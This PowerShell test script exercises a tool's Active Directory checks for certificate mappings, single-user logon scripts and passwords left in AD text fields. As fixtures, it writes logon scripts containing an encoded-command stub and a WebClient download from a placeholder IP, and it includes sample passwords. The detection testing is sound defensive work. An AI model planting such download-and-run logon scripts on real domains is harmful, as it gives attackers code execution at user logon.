# Check of the domain account checks in CP-Extras.ps1: explicit certificate mappings, logon scripts of a user's own,
# and passwords written in AD text attributes. Get-ADUser is replaced by a stub, so no domain is needed.
# Run: powershell -ExecutionPolicy Bypass -File .\tests\Test-DcAccountChecks.ps1   (no admin rights; writes only under TEMP)
param([string]$Extras = (Join-Path (Split-Path $PSScriptRoot) 'CP-Extras.ps1'))
$ast = [System.Management.Automation.Language.Parser]::ParseFile($Extras, [ref]$null, [ref]$null)
foreach ($f in $ast.FindAll({ $args[0] -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $args[0].Name -in 'Get-ExtraCertMappedUsers', 'Get-ExtraOwnLogonScripts', 'Test-AdTextPassword' }, $true)) {
    . ([scriptblock]::Create($f.Extent.Text)) }
$rx = $ast.FindAll({ $args[0] -is [System.Management.Automation.Language.AssignmentStatementAst] -and "$($args[0].Left)" -eq '$AdPwRx' }, $false) | Select-Object -First 1
if (-not $rx) { throw '$AdPwRx not found in CP-Extras.ps1' }
. ([scriptblock]::Create($rx.Extent.Text))
$root = Join-Path ([IO.Path]::GetTempPath()) "cp-dcacct-$PID"
$scripts = Join-Path $root (Join-Path 'SYSVOL' (Join-Path 'domain' 'scripts')); New-Item -ItemType Directory $scripts -Force | Out-Null
$oldRoot = $env:SystemRoot
try {
    $env:SystemRoot = $root
    Set-Content (Join-Path $scripts 'drives.cmd') "@echo off`r`nnet use S: \\corp\share"
    Set-Content (Join-Path $scripts 'print.cmd') "powershell -EncodedCommand SQBFAFgA"
    Set-Content (Join-Path $scripts 'hr.cmd') "net use H: \\corp\hr"
    $script:users = @(
        [pscustomobject]@{ SamAccountName = 'a'; scriptPath = 'drives.cmd' }, [pscustomobject]@{ SamAccountName = 'b'; scriptPath = 'drives.cmd' },
        [pscustomobject]@{ SamAccountName = 'c'; scriptPath = 'drives.cmd' }, [pscustomobject]@{ SamAccountName = 'd'; scriptPath = 'print.cmd' },
        [pscustomobject]@{ SamAccountName = 'e'; scriptPath = 'hr.cmd' })
    function Get-ADUser { param($LDAPFilter, $Properties)
        if ($LDAPFilter -eq '(scriptPath=*)') { return $script:users }
        if ($LDAPFilter -eq '(altSecurityIdentities=*)') { return [pscustomobject]@{ SamAccountName = 'm'; altSecurityIdentities = @('X509:<I>CN=CA<S>CN=x') } } }
    $Cfg = @{ KeepLogonScripts = @() }
    $got = @(Get-ExtraOwnLogonScripts | Where-Object Remove | ForEach-Object { "$($_.User.SamAccountName):$($_.Why)" })
    if ($got -notcontains 'd:downloads or runs encoded code') { throw "logon scripts: the encoded one was not found (got $($got -join ', '))" }
    if ($got -notcontains 'e:not the logon script the other accounts share') { throw "logon scripts: the odd one was not found (got $($got -join ', '))" }
    if ($got -match '^[abc]:') { throw "logon scripts: the shared script was flagged (got $($got -join ', '))" }
    $Cfg = @{ KeepLogonScripts = @('hr.cmd') }
    if (@(Get-ExtraOwnLogonScripts | Where-Object { $_.Script -eq 'hr.cmd' })) { throw 'logon scripts: KeepLogonScripts was not honoured' }
    # no script shared by 3 or more: a plain script is reported, never removed; a downloading one is removed
    Set-Content (Join-Path $scripts 'pull.cmd') "powershell (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a')"
    $script:users = @([pscustomobject]@{ SamAccountName = 'y'; scriptPath = 'hr.cmd' }, [pscustomobject]@{ SamAccountName = 'z'; scriptPath = 'hr.cmd' },
                      [pscustomobject]@{ SamAccountName = 'w'; scriptPath = 'pull.cmd' }); $Cfg = @{}
    $r = @(Get-ExtraOwnLogonScripts)
    if (@($r | Where-Object { $_.Remove -and $_.Script -eq 'hr.cmd' })) { throw 'logon scripts: a script two people share was set for removal' }
    if (@($r | Where-Object { -not $_.Remove -and $_.Script -eq 'hr.cmd' }).Count -ne 2) { throw 'logon scripts: the two-person script was not reported' }
    if (-not @($r | Where-Object { $_.Remove -and $_.Script -eq 'pull.cmd' })) { throw 'logon scripts: the downloading script was not set for removal' }
    # a script another fix already quarantined: the account's pointer goes too; a missing UNC path is only reported
    Remove-Item (Join-Path $scripts 'pull.cmd')
    $script:users = @([pscustomobject]@{ SamAccountName = 'v'; scriptPath = 'pull.cmd' }, [pscustomobject]@{ SamAccountName = 'u'; scriptPath = '\\fs1\logon\map.cmd' })
    $r = @(Get-ExtraOwnLogonScripts)
    if (-not @($r | Where-Object { $_.Remove -and $_.Script -eq 'pull.cmd' })) { throw 'logon scripts: a script gone from NETLOGON was not set for removal' }
    if (-not @($r | Where-Object { $_.Gone -and $_.Script -eq 'pull.cmd' })) { throw 'logon scripts: a script gone from NETLOGON is not marked as gone, so the log would send the user to look for it' }
    if (@($r | Where-Object { $_.Remove -and $_.Script -like '\\*' })) { throw 'logon scripts: a UNC logon script was set for removal' }
    if (-not @(Get-ExtraCertMappedUsers)) { throw 'certificate mappings: not found' }
    foreach ($t in 'New starter, pwd Abc#2041', 'reset to Winter9876', 'login: Qx!77z') { if ($t -notmatch $AdPwRx) { throw "AD text password not matched: $t" } }
    foreach ($t in 'Sales team', 'Second floor, desk 4', '') { if ($t -match $AdPwRx) { throw "AD text without a password matched: '$t'" } }
    # cleared only when it clearly holds a password
    foreach ($t in 'pw: Harbor!2024', 'New starter, pwd Abc#2041', 'password is Lantern77', 'login = Qx!77zt', 'note Rv8#mq2Lp') { if (-not (Test-AdTextPassword $t)) { throw "AD text password not set for clearing: $t" } }
    foreach ($t in 'ext. 4417', 'Temp contractor until 2027', 'j.doe2024@example.org', '+1 (555) 010-4477', 'Badge 008812, room 3104', 'Started 2025-03-14', 'Password reset at the desk', 'uses LAPTOP-0042', 'Shift 08:00am-4:00pm', 'https://example.org/team7', '') {
        if (Test-AdTextPassword $t) { throw "AD text without a password set for clearing: '$t'" } }
    'DC account checks: certificate mappings, own logon scripts and AD text passwords found; shared and two-person scripts, KeepLogonScripts and plain notes left'
} finally { $env:SystemRoot = $oldRoot; Remove-Item -LiteralPath $root -Recurse -Force -ErrorAction SilentlyContinue }
